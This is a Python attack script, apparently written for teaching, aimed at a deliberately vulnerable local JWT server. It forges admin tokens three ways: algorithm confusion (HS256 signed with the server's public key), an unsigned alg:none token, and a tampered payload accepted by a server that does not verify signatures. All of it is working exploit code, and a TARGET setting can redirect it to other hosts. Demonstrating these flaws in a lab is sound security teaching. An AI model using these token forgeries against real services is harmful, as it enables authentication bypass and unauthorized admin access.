# Attack script for the deliberately-vulnerable JWT server (Server.js).
# Demonstrates three server-side JWT vulnerabilities. Stdlib only.
#   VULN 1 (/account): alg confusion -> sign HS256 with the PUBLIC key as HMAC secret
#   VULN 2 (/admin):   alg:none      -> send an unsigned admin token
#   VULN 3 (/profile): decode-no-verify -> tamper the payload, keep the signature
#
# Usage: start the server (node Server.js), then:  python Script.py
# Target another host/port with:  TARGET=http://localhost:3999 python Script.py

import base64, hashlib, hmac, json, os, urllib.request, urllib.error

BASE = os.environ.get("TARGET", "http://localhost:3000")

# JWT Helpers
def b64u(raw):
    return base64.urlsafe_b64encode(raw).rstrip(b"=")

def enc(obj):
    return b64u(json.dumps(obj, separators=(",", ":")).encode())

def sign(signing_input, key):
    return b64u(hmac.new(key.encode(), signing_input, hashlib.sha256).digest())

def make_jwt(payload, key, alg="HS256"):
    signing_input = enc({"alg": alg, "typ": "JWT"}) + b"." + enc(payload)
    sig = b"" if alg == "none" else sign(signing_input, key)
    return (signing_input + b"." + sig).decode()


# HTTP Helpers
def get(path, token):
    req = urllib.request.Request(BASE + path, headers={"Authorization": "Bearer " + token})
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def login():
    #python obj --> json-formatted string --> bytes
    data = json.dumps({"username": "admin", "password": "password123"}).encode()
    
    #req body
    req = urllib.request.Request(BASE + "/login", data=data,
                                 headers={"Content-Type": "application/json"})
    
    #pulls out token
    with urllib.request.urlopen(req) as r:
        return json.loads(r.read())["token"]


# vulnerability 1
def attack_alg_confusion():
    # The public key is public: fetch it and use its bytes as the HMAC secret.
    with urllib.request.urlopen(BASE + "/public-key") as r:
        public_key = r.read().decode()
    forged = make_jwt({"user": "attacker", "role": "admin"}, public_key, alg="HS256")
    return get("/account", forged)


# vulnerability 2
def attack_alg_none():
    forged = make_jwt({"user": "attacker", "role": "admin"}, "", alg="none")
    return get("/admin", forged)


# vulnerability 3
def attack_tamper(captured_token):
    parts = captured_token.split(".")
    parts[1] = enc({"user": "attacker", "role": "admin"}).decode()
    return get("/profile", ".".join(parts))


def main():
    token = login()  # a legit user token the attacker has sniffed
    ok = True

    status, body = attack_alg_confusion()
    print(f"[VULN 1] alg confusion   -> /account {status}: {body}")
    ok &= status == 200

    status, body = attack_alg_none()
    print(f"[VULN 2] alg:none        -> /admin   {status}: {body}")
    ok &= status == 200

    status, body = attack_tamper(token)
    print(f"[VULN 3] tampered payload -> /profile {status}: {body}")
    ok &= status == 200

    print("\nAll three attacks succeeded." if ok else "\nSome attack FAILED.")
    raise SystemExit(0 if ok else 1)


if __name__ == "__main__":
    main()
